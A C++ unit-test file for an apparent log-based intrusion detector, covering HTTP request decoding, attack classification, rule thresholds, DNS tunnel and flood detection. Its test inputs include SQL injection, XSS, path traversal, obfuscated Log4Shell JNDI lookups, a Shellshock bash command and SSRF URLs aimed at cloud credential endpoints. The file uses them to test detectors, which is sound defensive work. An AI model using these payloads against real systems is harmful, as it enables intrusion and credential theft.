// SPDX-License-Identifier: MIT
// Request decoding (http_request.h) and detection on the
// decoded request (http_classifier.h, libinjection).
#include <gtest/gtest.h>
#include <unistd.h>
#include <fstream>
#include <memory>
#include <set>
#include <string>
#include "http_classifier.h"
#include "http_events.h"
#include "http_request.h"
#include "log_parser.h"
#include "rule_engine.h"
#include "test_support.h"

namespace {
std::string rules_path() {
    static std::string p = [] {
        std::string path = tmp_path("http_detection_rules_") + std::to_string(getpid()) + ".yaml";
        std::ofstream(path) << R"(
- {name: SQLI, type: threshold, match_type: http_sqli, threshold: 1, window_seconds: 60, severity: high, action: alert}
- {name: XSS, type: threshold, match_type: http_xss, threshold: 1, window_seconds: 60, severity: high, action: alert}
- {name: TRAV, type: threshold, match_type: http_traversal, threshold: 1, window_seconds: 60, severity: high, action: alert}
- {name: SCAN, type: threshold, match_type: http_scanner, threshold: 1, window_seconds: 60, severity: low, action: alert, patterns: [nikto, sqlmap]}
- {name: JNDI, type: threshold, match_type: http_jndi, threshold: 1, window_seconds: 60, severity: critical, action: alert}
- {name: SHOCK, type: threshold, match_type: http_shellshock, threshold: 1, window_seconds: 60, severity: critical, action: alert}
- {name: SSRF, type: threshold, match_type: http_ssrf, threshold: 1, window_seconds: 60, severity: high, action: alert}
)";
        return path;
    }();
    return p;
}

const HttpClassifier& classifier() {
    static RuleEngine rules(rules_path());
    static HttpClassifier c(rules);
    return c;
}

std::set<std::string> types(const std::string& target, const std::string& ua = "Mozilla/5.0 (X11; Linux x86_64)",
                            const std::string& referer = "-") {
    std::set<std::string> out;
    for (const auto& f : classifier().classify(make_http_request("GET", target, 200, ua, referer))) out.insert(f.type);
    return out;
}

bool has(const std::set<std::string>& s, const char* t) { return s.count(t) > 0; }
}  // namespace

// ---------------- decoding ----------------
TEST(HttpDecode, RepeatedPercentEncodingIsUndone) {
    auto r = make_http_request("GET", "/a?x=%2527", 200, "", "");
    ASSERT_EQ(r.args.size(), 1u);
    EXPECT_EQ(r.args[0].second, "'");
    EXPECT_EQ(r.extra_decode_layers, 1);
}

TEST(HttpDecode, OverlongUtf8AndIisUnicodeAndBackslash) {
    auto r = make_http_request("GET", "/static/%c0%ae%c0%ae%5c%u002e%u002e/x", 200, "", "");
    EXPECT_TRUE(r.overlong_utf8);
    EXPECT_TRUE(r.backslash);
    EXPECT_EQ(r.path_decoded, "/static/..\\../x");
    EXPECT_TRUE(r.path_escapes_root);
}

TEST(HttpDecode, PathIsResolved) {
    bool esc = false;
    EXPECT_EQ(httpnorm::resolve_path("/a/./b/../c", esc), "/a/c");
    EXPECT_FALSE(esc);
    EXPECT_EQ(httpnorm::resolve_path("/a/../../c", esc), "/c");
    EXPECT_TRUE(esc);
}

TEST(HttpDecode, QueryArgsPlusAndNulAndNginxEscapes) {
    auto r = make_http_request("GET", "/s?q=a+b&f=x%00.png&n=\\x22hi\\x22", 200, "", "");
    ASSERT_EQ(r.args.size(), 3u);
    EXPECT_EQ(r.args[0].second, "a b");
    EXPECT_EQ(r.args[1].second, std::string("x\0.png", 6));
    EXPECT_TRUE(r.null_byte);
    EXPECT_EQ(r.args[2].second, "\"hi\"");
}

TEST(HttpDecode, AbsoluteFormTargetAndFragment) {
    auto r = make_http_request("GET", "http://example.test/p/q?a=1#frag", 200, "", "");
    EXPECT_EQ(r.path, "/p/q");
    ASSERT_EQ(r.args.size(), 1u);
    EXPECT_EQ(r.args[0].second, "1");
}

// ---------------- detection ----------------
TEST(HttpDetect, SqlInjectionShapes) {
    EXPECT_TRUE(has(types("/item?id=1%20UNION%20SELECT%20name,pass%20FROM%20users--"), "http_sqli"));
    EXPECT_TRUE(has(types("/item?id=1'%20AND%20'1'='1"), "http_sqli"));
    EXPECT_TRUE(has(types("/item?id=1;%20DROP%20TABLE%20t--"), "http_sqli"));
    EXPECT_TRUE(has(types("/item?id=1/**/UNION/**/SELECT/**/1,2"), "http_sqli"));
    EXPECT_TRUE(has(types("/item?id=%2531%2527%2520OR%25201%253D1--"), "http_sqli"));  // double encoded
    EXPECT_TRUE(has(types("/", "x' OR '1'='1"), "http_sqli"));                          // in the User-Agent
}

TEST(HttpDetect, XssShapes) {
    EXPECT_TRUE(has(types("/search?q=%3Cscript%3Ealert(1)%3C/script%3E"), "http_xss"));
    EXPECT_TRUE(has(types("/search?q=%3Cimg%20src=x%20onerror=alert(1)%3E"), "http_xss"));
    EXPECT_TRUE(has(types("/go?u=javascript:alert(document.domain)"), "http_xss"));
    EXPECT_TRUE(has(types("/c?m=%3Csvg/onload=alert(1)%3E"), "http_xss"));
}

TEST(HttpDetect, TraversalShapes) {
    EXPECT_TRUE(has(types("/../../../etc/passwd"), "http_traversal"));
    EXPECT_TRUE(has(types("/static/%252e%252e/%252e%252e/%252e%252e/etc/passwd"), "http_traversal"));
    EXPECT_TRUE(has(types("/static/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/hosts"), "http_traversal"));
    EXPECT_TRUE(has(types("/view?file=..%5c..%5c..%5cwindows%5cwin.ini"), "http_traversal"));
    EXPECT_TRUE(has(types("/view?file=/etc/passwd"), "http_traversal"));
    EXPECT_TRUE(has(types("/view?file=C:%5cWindows%5csystem32%5cdrivers%5cetc%5chosts"), "http_traversal"));
    EXPECT_TRUE(has(types("/view?page=../../app/config.php%00.html"), "http_traversal"));
    EXPECT_TRUE(has(types("/view?f=....//....//....//etc/group"), "http_traversal"));
    EXPECT_TRUE(has(types("/view?f=../../config/database.yml"), "http_traversal"));
    EXPECT_TRUE(has(types("/view?f=../../../app/main"), "http_traversal"));
}

TEST(HttpDetect, ScannerByUserAgentPattern) {
    EXPECT_TRUE(has(types("/", "Mozilla/5.00 (Nikto/2.5.0)"), "http_scanner"));
    EXPECT_FALSE(has(types("/", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"), "http_scanner"));
}

TEST(HttpDetect, Log4ShellLookupsAlsoWhenHidden) {
    const char* plain = "${jndi:ldap://203.0.113.5:1389/a}";
    EXPECT_TRUE(has(types("/", plain), "http_jndi"));
    EXPECT_TRUE(has(types("/", "Mozilla/5.0", plain), "http_jndi"));  // Referer
    EXPECT_TRUE(has(types("/?q=%24%7Bjndi%3Armi%3A%2F%2Fx%2Fy%7D"), "http_jndi"));
    EXPECT_TRUE(has(types("/%24%7Bjndi:dns://x.example%7D/"), "http_jndi"));
    for (const char* ua : {"${${lower:j}ndi:ldap://x/a}", "${${::-j}${::-n}${::-d}${::-i}:ldap://x/a}",
                           "${j${env:NOPE:-n}di:ldap://x/a}", "${${upper:J}NDI:LDAP://x/a}",
                           "${${date:'j'}ndi:ldap://x/a}", "${jndi:ldap://${env:USER}.x.example/a}",
                           "${${lower:${lower:j}}ndi:ldap://x/a}"}) {
        EXPECT_TRUE(has(types("/", ua), "http_jndi")) << ua;
    }
    EXPECT_TRUE(HttpClassifier::has_jndi("$" "{JnDi:ldap://x}"));
    EXPECT_FALSE(HttpClassifier::has_jndi("${user.name} and ${jndi"));
    EXPECT_FALSE(HttpClassifier::has_jndi("price ${amount} jndi: none"));
}

// Neither a long run of harmless lookups nor a long list of arguments can
// push a payload out of reach.
TEST(HttpDetect, NoCountLimitsToHideBehind) {
    std::string many;
    for (int i = 0; i < 200; i++) many += "${a}";
    EXPECT_TRUE(HttpClassifier::has_jndi(many + "${jndi:ldap://x/a}"));
    std::string q = "/s?";
    for (int i = 0; i < 400; i++) q += "a" + std::to_string(i) + "=1&";
    q += "id=1%20UNION%20SELECT%20password%20FROM%20users--";
    EXPECT_TRUE(has(types(q), "http_sqli"));
}

TEST(HttpDetect, Shellshock) {
    EXPECT_TRUE(has(types("/cgi-bin/status", "() { :; }; /bin/bash -c 'id'"), "http_shellshock"));
    EXPECT_TRUE(has(types("/cgi-bin/status", "Mozilla/5.0", " (){ :;}; echo x"), "http_shellshock"));
    EXPECT_TRUE(has(types("/cgi-bin/x?v=%28%29%20%7B%20%3A%3B%20%7D%3B%20id"), "http_shellshock"));
    EXPECT_FALSE(HttpClassifier::is_shellshock("Mozilla/5.0 (X11) () {"));
    EXPECT_FALSE(HttpClassifier::is_shellshock("(compatible) {x}"));
}

TEST(HttpDetect, CloudMetadataAddresses) {
    EXPECT_TRUE(has(types("/fetch?url=http://169.254.169.254/latest/meta-data/iam/"), "http_ssrf"));
    EXPECT_TRUE(has(types("/fetch?url=http%3A%2F%2Fmetadata.google.internal%2FcomputeMetadata%2Fv1%2F"), "http_ssrf"));
    EXPECT_TRUE(has(types("/fetch?url=http://[fd00:ec2::254]/latest/"), "http_ssrf"));
    EXPECT_TRUE(has(types("/fetch?url=http://2852039166/latest/"), "http_ssrf"));
    EXPECT_TRUE(has(types("/fetch?url=http://user@0xA9FEA9FE/"), "http_ssrf"));
    EXPECT_TRUE(has(types("/fetch?url=http://0251.0376.0251.0376/"), "http_ssrf"));
    EXPECT_TRUE(has(types("/proxy/http://169.254.170.2/v2/credentials"), "http_ssrf"));
    EXPECT_EQ(HttpClassifier::metadata_address("http://2852039166/"), "2852039166");
    EXPECT_EQ(HttpClassifier::metadata_address("order 2852039166"), "");
}

// Everyday requests that look a bit like attacks must stay quiet.
TEST(HttpDetect, BenignLookalikesAreNotFlagged) {
    for (const char* t : {
             "/search?q=select+a+union+rep+for+the+meeting",
             "/search?q=drop+me+a+line",
             "/search?q=O%27Reilly+books",
             "/search?q=1+%2B+1+%3D+2",
             "/login?next=../account",
             "/login?next=../../orders",
             "/search?q=credit+union+select+savings",
             "/search?q=drop+table+lamp+delete+sale",
             "/docs/guide/../index.html",
             "/search?q=%3C3+cats",
             "/search?q=what+is+%3Cdiv%3E+in+html",
             "/api/items?sort=-created&limit=20",
             "/p?email=alice%40example.com&name=Bob+O%27Neil",
             "/static/app.min.js?v=3.2.1",
             "/mail?tpl=Hello+%24%7Bname%7D",
             "/docs?q=()+%3D%3E+%7B+%7D",
             "/net?gw=169.254.1.1",
             "/net?gw=192.168.169.254",
             "/order?id=2852039166",
         }) {
        EXPECT_TRUE(types(t).empty()) << t << " -> " << *types(t).begin();
    }
    for (const char* ua : {"Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
                           "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15",
                           "curl/8.5.0", "python-requests/2.31.0", "Go-http-client/1.1",
                           "Googlebot/2.1 (+http://www.google.com/bot.html)"}) {
        EXPECT_TRUE(types("/", ua).empty()) << ua;
    }
}

// ---------------- whole line, as live and replay see it ----------------
TEST(HttpEvents, NginxLineToEventsWithDetail) {
    LogParser p("config/parsers/s01-parse/nginx-access.yaml");
    ParsedLine pl;
    ASSERT_TRUE(p.parse_line("198.51.100.7 - - [10/Dec/2026:17:09:34 +0000] \"GET /item?id=1%20UNION%20SELECT%201,2-- "
                             "HTTP/1.1\" 200 512 \"-\" \"curl/8.0\"",
                             pl));
    EXPECT_EQ(pl.fields["status"], "200");
    auto events = http_events_from_line(pl, classifier(), "http_log", 0);
    ASSERT_EQ(events.size(), 1u);
    EXPECT_EQ(events[0].type, "http_sqli");
    EXPECT_EQ(events[0].src_ip, "198.51.100.7");
    EXPECT_EQ(events[0].status, 200);
    EXPECT_EQ(events[0].event_time_ms, 1796922574000LL);
    EXPECT_EQ(events[0].detail.rfind("arg id: ", 0), 0u) << events[0].detail;
}

TEST(HttpEvents, CommonLogFormatAndOddRequestLines) {
    LogParser p("config/parsers/s01-parse/nginx-access.yaml");
    ParsedLine pl;
    ASSERT_TRUE(p.parse_line("198.51.100.8 - - [10/Dec/2026:17:09:34 +0000] \"GET /x HTTP/1.0\" 404 0", pl));
    EXPECT_EQ(pl.fields["status"], "404");
    ASSERT_TRUE(p.parse_line("198.51.100.8 - - [10/Dec/2026:17:09:34 +0000] \"-\" 400 0 \"-\" \"-\"", pl));
    EXPECT_EQ(pl.fields["status"], "400");
    ASSERT_TRUE(p.parse_line("198.51.100.8 - - [10/Dec/2026:17:09:34 +0000] \"GET /a\\x22b HTTP/1.1\" 200 1 "
                             "\"-\" \"agent \\\"quoted\\\"\"",
                             pl));
    EXPECT_EQ(pl.fields["target"], "/a\\x22b");
}

TEST(HttpEvents, HugeHostileLineDoesNotCrash) {
    LogParser p("config/parsers/s01-parse/nginx-access.yaml");
    std::string line = "198.51.100.9 - - [10/Dec/2026:17:09:34 +0000] \"GET /?" + std::string(16000, '(') +
                       " HTTP/1.1\" 200 1 \"-\" \"x\"";
    ParsedLine pl;
    if (p.parse_line(line, pl)) {
        auto events = http_events_from_line(pl, classifier(), "http_log", 0);
        SUCCEED();
    }
}

// ---------------- rule options ----------------
namespace {
std::unique_ptr<RuleEngine> engine_with(const std::string& yaml) {
    static int n = 0;
    std::string path = tmp_path("c3_rules_") + std::to_string(getpid()) + "_" + std::to_string(n++) + ".yaml";
    std::ofstream(path) << yaml;
    return std::make_unique<RuleEngine>(path);
}
Event ev(const std::string& type, const std::string& ip, int64_t t, const std::string& user = "",
         const std::string& detail = "", const std::string& target = "", int status = 0) {
    Event e;
    e.type = type; e.src_ip = ip; e.event_time_ms = t; e.user = user; e.detail = detail; e.target = target;
    e.status = status; e.severity = 3;
    return e;
}
constexpr int64_t T = 1796000000000LL;
}  // namespace

TEST(RuleOptions, DistinctSourcesAcrossEverything) {
    auto re = engine_with(
        "- {name: STUFF, type: threshold, match_type: ssh_failed, detail_contains: invalid user, group_by: global,"
        " distinct: src_ip, threshold: 5, window_seconds: 600, severity: medium, action: alert}\n");
    int alerts = 0;
    for (int i = 0; i < 4; i++) alerts += re->process(ev("ssh_failed", "198.51.100." + std::to_string(i), T + i * 1000, "u", "invalid user")).size();
    // the same source again doesn't count twice; a valid-user failure doesn't count at all
    alerts += re->process(ev("ssh_failed", "198.51.100.0", T + 5000, "u", "invalid user")).size();
    alerts += re->process(ev("ssh_failed", "198.51.100.9", T + 6000, "alice", "")).size();
    EXPECT_EQ(alerts, 0);
    EXPECT_EQ(re->process(ev("ssh_failed", "198.51.100.4", T + 7000, "u", "invalid user")).size(), 1u);
}

TEST(RuleOptions, DistinctOldValuesExpire) {
    auto re = engine_with(
        "- {name: D, type: threshold, match_type: ssh_failed, group_by: global, distinct: src_ip, threshold: 3,"
        " window_seconds: 60, severity: low, action: alert}\n");
    re->process(ev("ssh_failed", "10.0.0.1", T));
    re->process(ev("ssh_failed", "10.0.0.2", T + 1000));
    EXPECT_TRUE(re->process(ev("ssh_failed", "10.0.0.3", T + 120000)).empty());  // first two are too old
}

TEST(RuleOptions, StatusFilterAndDistinctPaths) {
    auto re = engine_with(
        "- {name: RECON, type: threshold, match_type: http_request, status: [404], distinct: target, threshold: 3,"
        " window_seconds: 60, severity: medium, action: alert}\n");
    re->process(ev("http_request", "10.0.0.1", T, "", "", "/a", 404));
    re->process(ev("http_request", "10.0.0.1", T + 1, "", "", "/a", 404));  // same path
    re->process(ev("http_request", "10.0.0.1", T + 2, "", "", "/b", 200));  // not a 404
    re->process(ev("http_request", "10.0.0.2", T + 3, "", "", "/c", 404));  // other source
    EXPECT_TRUE(re->process(ev("http_request", "10.0.0.1", T + 4, "", "", "/b", 404)).empty());
    EXPECT_EQ(re->process(ev("http_request", "10.0.0.1", T + 5, "", "", "/c", 404)).size(), 1u);
}

TEST(RuleOptions, CooldownLimitsRepeatAlerts) {
    auto re = engine_with(
        "- {name: ONE, type: threshold, match_type: http_sqli, threshold: 1, window_seconds: 60, cooldown_seconds: 300,"
        " severity: high, action: alert}\n");
    int n = 0;
    for (int i = 0; i < 100; i++) n += re->process(ev("http_sqli", "10.0.0.1", T + i * 1000)).size();
    EXPECT_EQ(n, 1);
    EXPECT_EQ(re->process(ev("http_sqli", "10.0.0.2", T + 1000)).size(), 1u);   // other source unaffected
    EXPECT_EQ(re->process(ev("http_sqli", "10.0.0.1", T + 301000)).size(), 1u); // after the cooldown
}

TEST(RuleOptions, ThresholdStateIsCappedAtThreshold) {
    auto re = engine_with(
        "- {name: FLOOD, type: threshold, match_type: http_request, threshold: 1000, window_seconds: 10,"
        " severity: low, action: alert}\n");
    int n = 0;
    for (int i = 0; i < 2500; i++) n += re->process(ev("http_request", "10.0.0.1", T + i)).size();
    EXPECT_EQ(n, 2);
}

TEST(RuleOptions, BadOptionsAreRejected) {
    EXPECT_THROW(engine_with("- {name: X, type: threshold, match_type: ssh_failed, threshold: 2, window_seconds: 9,"
                             " severity: low, action: alert, group_by: country}\n"),
                 std::runtime_error);
    EXPECT_THROW(engine_with("- {name: X, type: threshold, match_type: http_request, threshold: 2, window_seconds: 9,"
                             " severity: low, action: alert, status: [999]}\n"),
                 std::runtime_error);
}

TEST(SshParserDetail, InvalidUserFailureCarriesDetail) {
    LogParser p("config/parsers/s01-parse/ssh-auth.yaml");
    ParsedLine pl;
    ASSERT_TRUE(p.parse_line("Dec 10 17:00:01 host sshd[9]: Failed password for invalid user oracle from 198.51.100.3 port 4 ssh2", pl));
    Event e = event_from_typed_line(pl, "ssh_log", 0);
    EXPECT_EQ(e.type, "ssh_failed");
    EXPECT_EQ(e.user, "oracle");
    EXPECT_EQ(e.detail, "invalid user");
    ASSERT_TRUE(p.parse_line("Dec 10 17:00:01 host sshd[9]: Failed password for alice from 198.51.100.3 port 4 ssh2", pl));
    e = event_from_typed_line(pl, "ssh_log", 0);
    EXPECT_EQ(e.user, "alice");
    EXPECT_EQ(e.detail, "");
}

TEST(RuleOptions, ResetOnClearsTheCount) {
    auto re = engine_with(
        "- {name: B, type: threshold, match_type: ssh_failed, threshold: 3, window_seconds: 600, reset_on: [ssh_success],"
        " severity: high, action: alert}\n");
    re->process(ev("ssh_failed", "10.0.0.1", T));
    re->process(ev("ssh_failed", "10.0.0.1", T + 1000));
    re->process(ev("ssh_success", "10.0.0.1", T + 2000));  // the user got in
    EXPECT_TRUE(re->process(ev("ssh_failed", "10.0.0.1", T + 3000)).empty());
    re->process(ev("ssh_failed", "10.0.0.1", T + 4000));
    EXPECT_EQ(re->process(ev("ssh_failed", "10.0.0.1", T + 5000)).size(), 1u);
}

TEST(RuleOptions, SumOfScores) {
    auto re = engine_with(
        "- {name: ANOM, type: threshold, match_type: http_anomaly, sum: score, threshold: 10, window_seconds: 60,"
        " severity: medium, action: alert}\n");
    Event e = ev("http_anomaly", "10.0.0.1", T);
    e.score = 4;
    EXPECT_TRUE(re->process(e).empty());
    e.event_time_ms = T + 1000;
    EXPECT_TRUE(re->process(e).empty());  // 8
    e.event_time_ms = T + 120000;         // the first two have aged out
    EXPECT_TRUE(re->process(e).empty());
    e.event_time_ms = T + 121000;
    EXPECT_TRUE(re->process(e).empty());  // 8 again
    e.event_time_ms = T + 122000;
    EXPECT_EQ(re->process(e).size(), 1u); // 12
}

TEST(HttpAnomaly, ScoresOddRequestsNotNormalOnes) {
    EXPECT_EQ(http_anomaly_score(make_http_request("GET", "/index.html?a=1", 200, "Mozilla/5.0", "-")).first, 0);
    auto [s1, why1] = http_anomaly_score(make_http_request("GET", "/a/%252e%252e/%c0%ae/x", 404, "", "-"));
    EXPECT_GE(s1, 3 + 5 + 2);
    EXPECT_NE(why1.find("double encoding"), std::string::npos);
    EXPECT_NE(why1.find("overlong UTF-8"), std::string::npos);
    EXPECT_NE(why1.find("no User-Agent"), std::string::npos);
    EXPECT_EQ(http_anomaly_score(make_http_request("TRACE", "/", 405, "curl/8", "-")).first, 3 + 1);
}

// ---------------- DNS ----------------
#include "dns_events.h"

TEST(DnsEvents, DnsmasqAndIsoLinesParse) {
    LogParser p("config/parsers/s01-parse/dns-query.yaml");
    ParsedLine pl;
    ASSERT_TRUE(p.parse_line("Dec 10 17:00:00 host dnsmasq[812]: query[TXT] AbC.Example.COM. from 192.0.2.10", pl));
    Event e = dns_event_from_line(pl, "dns_log", 0);
    EXPECT_EQ(e.type, "dns_query");
    EXPECT_EQ(e.src_ip, "192.0.2.10");
    EXPECT_EQ(e.target, "abc.example.com");
    EXPECT_EQ(e.detail, "TXT");
    EXPECT_FALSE(e.persist);
    ASSERT_TRUE(p.parse_line("2026-12-10T23:14:58+0530 query[16] "
                             "nbswy3dpeb3w64tmmqqgc3tdmfzxi5lsmvzxi2lom5zxe.t.example.net from 198.18.0.4#51347",
                             pl));
    e = dns_event_from_line(pl, "dns_log", 0);
    EXPECT_EQ(e.src_ip, "198.18.0.4");
    EXPECT_EQ(e.detail, "TXT, long label 45");
    EXPECT_EQ(e.event_time_ms, 1796924698000LL);
}

TEST(DnsEvents, TunnelRuleCountsDistinctLongNamesPerSource) {
    RuleEngine rules("config/rules.yaml");
    LogParser p("config/parsers/s01-parse/dns-query.yaml");
    auto feed = [&](const std::string& ip, const std::string& name, int sec) {
        ParsedLine pl;
        std::string line = "2026-12-10T23:14:" + std::string(sec < 10 ? "0" : "") + std::to_string(sec) +
                           "+0530 query[1] " + name + " from " + ip + "#1";
        EXPECT_TRUE(p.parse_line(line, pl)) << line;
        return rules.process(dns_event_from_line(pl, "dns_log", 0)).size();
    };
    std::size_t alerts = 0;
    // a browser loading a page: a few CDN names with hash labels, repeated
    for (int i = 0; i < 60; i++) alerts += feed("192.0.2.20", "a3f9c2e1d4b5a6978877665544332211" + std::to_string(i % 8) + ".cdn.example", i % 60);
    EXPECT_EQ(alerts, 0u);
    // a tunnel: a new encoded name every query
    for (int i = 0; i < 45; i++) alerts += feed("192.0.2.30", "mzxw6ytboi4dcmrq" + std::to_string(100000 + i * 7919) + "qq.t.example.org", i);
    EXPECT_EQ(alerts, 1u);
}

// ---------------- kernel-side: flood surge detector ----------------
#include "surge_detector.h"

TEST(SurgeDetector, LearnsTheUsualRateAndFlagsJumps) {
    SurgeDetector d({250, 4.0, 0.2, 30});
    for (int i = 0; i < 60; i++) EXPECT_FALSE(d.update(40 + (i % 5)));  // normal: ~40/s
    EXPECT_NEAR(d.usual(), 42, 3);
    EXPECT_FALSE(d.update(200));   // under the floor (and learned from)
    double before = d.usual();
    EXPECT_TRUE(d.update(900));    // over the floor and 4x usual
    // a long flood isn't learned as normal
    for (int i = 0; i < 100; i++) EXPECT_TRUE(d.update(1200));
    EXPECT_EQ(d.usual(), before);
}

TEST(SurgeDetector, BusyServerRaisesTheBar) {
    SurgeDetector d({250, 4.0, 0.2, 30});
    for (int i = 0; i < 100; i++) EXPECT_FALSE(d.update(3000));  // a busy server's normal load
    EXPECT_FALSE(d.update(6000));                                 // 2x: still normal enough
    EXPECT_TRUE(d.update(20000));
}

TEST(SurgeDetector, NothingDuringWarmup) {
    SurgeDetector d({250, 4.0, 0.05, 30});
    for (int i = 0; i < 30; i++) EXPECT_FALSE(d.update(i == 10 ? 50000 : 100));
    EXPECT_TRUE(d.update(5000));
}

TEST(KernelRules, KernelSignalsAlertOnlyAndAreSpoofable) {
    RuleEngine rules("config/rules.yaml");
    for (const char* name : {"PORT_SCAN", "ICMP_SWEEP", "SYN_FLOOD", "UDP_FLOOD", "TRAFFIC_SURGE"}) {
        bool found = false;
        for (const auto& r : rules.get_rules()) {
            if (r.name != name) continue;
            found = true;
            EXPECT_EQ(r.action, "alert") << name;
            EXPECT_TRUE(r.spoofable) << name;
        }
        EXPECT_TRUE(found) << name;
    }
}

TEST(RuleOptions, DistributedFloodCountsPerPathAcrossSources) {
    RuleEngine rules("config/rules.yaml");
    std::size_t alerts = 0;
    // 60 sources, 6 requests each to the same page within 10 s: each source
    // is far under HTTP_FLOOD, the page is not
    for (int i = 0; i < 360; i++) {
        Event e = ev("http_request", "198.51.100." + std::to_string(i % 60), T + i * 20, "", "", "/product/x", 200);
        for (const auto& a : rules.process(e)) alerts += a.rule == "HTTP_FLOOD_DISTRIBUTED";
    }
    EXPECT_EQ(alerts, 1u);
    // a busy page at 40 requests per 10 s from many users never gets there
    RuleEngine quiet("config/rules.yaml");
    std::size_t q = 0;
    for (int i = 0; i < 2000; i++) {
        Event e = ev("http_request", "192.0.2." + std::to_string(i % 200), T + i * 250, "", "", "/search", 200);
        q += quiet.process(e).size();
    }
    EXPECT_EQ(q, 0u);
}

// ---------------- addresses and ranges for the kernel maps ----------------
#include "addr_prefix.h"

TEST(AddrPrefix, ParsesAndPrintsBothFamiliesAndRanges) {
    EXPECT_EQ(addrpfx::canonical("203.0.113.9"), "203.0.113.9");
    EXPECT_EQ(addrpfx::canonical("203.0.113.77/24"), "203.0.113.0/24");   // masked to the prefix
    EXPECT_EQ(addrpfx::canonical("0.0.0.0/0"), "0.0.0.0/0");
    EXPECT_EQ(addrpfx::canonical("2001:DB8:0:0::1"), "2001:db8::1");
    EXPECT_EQ(addrpfx::canonical("2001:db8:1:2:3::/64"), "2001:db8:1:2::/64");
    EXPECT_EQ(addrpfx::canonical("::ffff:198.51.100.4"), "198.51.100.4");  // IPv4-mapped prints as IPv4
    for (const char* bad : {"", "1.2.3", "1.2.3.4/33", "2001:db8::/129", "1.2.3.4/", "1.2.3.4/x", "host.example"}) {
        EXPECT_FALSE(addrpfx::parse(bad)) << bad;
    }
}

TEST(AddrPrefix, KernelKeyLayout) {
    auto k = *addrpfx::parse("10.1.2.0/24");
    EXPECT_EQ(k.prefixlen, 96u + 24u);
    EXPECT_EQ(k.addr[0], 0u);
    EXPECT_EQ(k.addr[2], htonl(0x0000ffffu));
    EXPECT_EQ(k.addr[3], htonl(0x0a010200u));
    auto v6 = *addrpfx::parse("2001:db8::/32");
    EXPECT_EQ(v6.prefixlen, 32u);
    EXPECT_EQ(v6.addr[0], htonl(0x20010db8u));
    addr16 a{};
    std::memcpy(a.w, v6.addr, 16);
    EXPECT_EQ(addrpfx::format_addr(a, true), "2001:db8::/64");
}

TEST(KernelRules, SynAndUdpSurgesHaveSeparateCooldowns) {
    RuleEngine rules("config/rules.yaml");
    auto surge = [](const char* kind, int64_t t) {
        Event e;
        e.type = "traffic_surge"; e.src_ip = "198.19.209.7"; e.target = kind; e.event_time_ms = t; e.severity = 4;
        return e;
    };
    EXPECT_EQ(rules.process(surge("UDP", T)).size(), 1u);
    EXPECT_EQ(rules.process(surge("UDP", T + 30000)).size(), 0u);   // same kind, within the cooldown
    EXPECT_EQ(rules.process(surge("SYN", T + 60000)).size(), 1u);   // the other kind isn't muted
}

// ---------------- IPv6 through the user-space pipeline ----------------
TEST(Ipv6Pipeline, SshNginxAndDnsLinesGiveCanonicalSources) {
    LogParser ssh("config/parsers/s01-parse/ssh-auth.yaml");
    ParsedLine pl;
    ASSERT_TRUE(ssh.parse_line("2026-12-10T17:00:00+0000 host sshd[42]: Failed password for root from "
                               "2001:DB8:0:0::7 port 50122 ssh2",
                               pl));
    EXPECT_EQ(event_from_typed_line(pl, "ssh_log", 0).src_ip, "2001:db8::7");
    // An IPv4 client on a dual-stack socket is logged as ::ffff:a.b.c.d;
    // it must count as the same source as plain a.b.c.d.
    ASSERT_TRUE(ssh.parse_line("2026-12-10T17:00:00+0000 host sshd[42]: Invalid user bob from ::ffff:198.51.100.4 "
                               "port 50122",
                               pl));
    EXPECT_EQ(event_from_typed_line(pl, "ssh_log", 0).src_ip, "198.51.100.4");

    LogParser web("config/parsers/s01-parse/nginx-access.yaml");
    ASSERT_TRUE(web.parse_line("2001:db8:0:1::20 - - [10/Dec/2026:17:09:34 +0000] \"GET /../../etc/passwd HTTP/1.1\" "
                               "404 0 \"-\" \"curl/8.0\"",
                               pl));
    auto events = http_events_from_line(pl, classifier(), "http_log", 0);
    ASSERT_FALSE(events.empty());
    for (const auto& e : events) EXPECT_EQ(e.src_ip, "2001:db8:0:1::20");

    LogParser dns("config/parsers/s01-parse/dns-query.yaml");
    ASSERT_TRUE(dns.parse_line("2026-12-10T23:14:58+0530 query[16] a.example.net from 2001:db8::53#51347", pl));
    EXPECT_EQ(dns_event_from_line(pl, "dns_log", 0).src_ip, "2001:db8::53");
}

TEST(Ipv6Pipeline, RulesFireForIpv6SourcesAndKernelPrefixes) {
    auto re = engine_with(
        "- {name: B, type: threshold, match_type: ssh_failed, threshold: 3, window_seconds: 60,"
        " severity: high, action: block, block_seconds: 60}\n");
    std::size_t alerts = 0;
    for (int i = 0; i < 3; i++) alerts += re->process(ev("ssh_failed", "2001:db8::9", T + i * 1000)).size();
    EXPECT_EQ(alerts, 1u);
    // Kernel IPv6 events name the source /64.
    alerts = 0;
    for (int i = 0; i < 3; i++) alerts += re->process(ev("ssh_failed", "2001:db8:1:2::/64", T + i * 1000)).size();
    EXPECT_EQ(alerts, 1u);
    EXPECT_TRUE(re->process(ev("ssh_failed", "not-an-address", T)).empty());
}
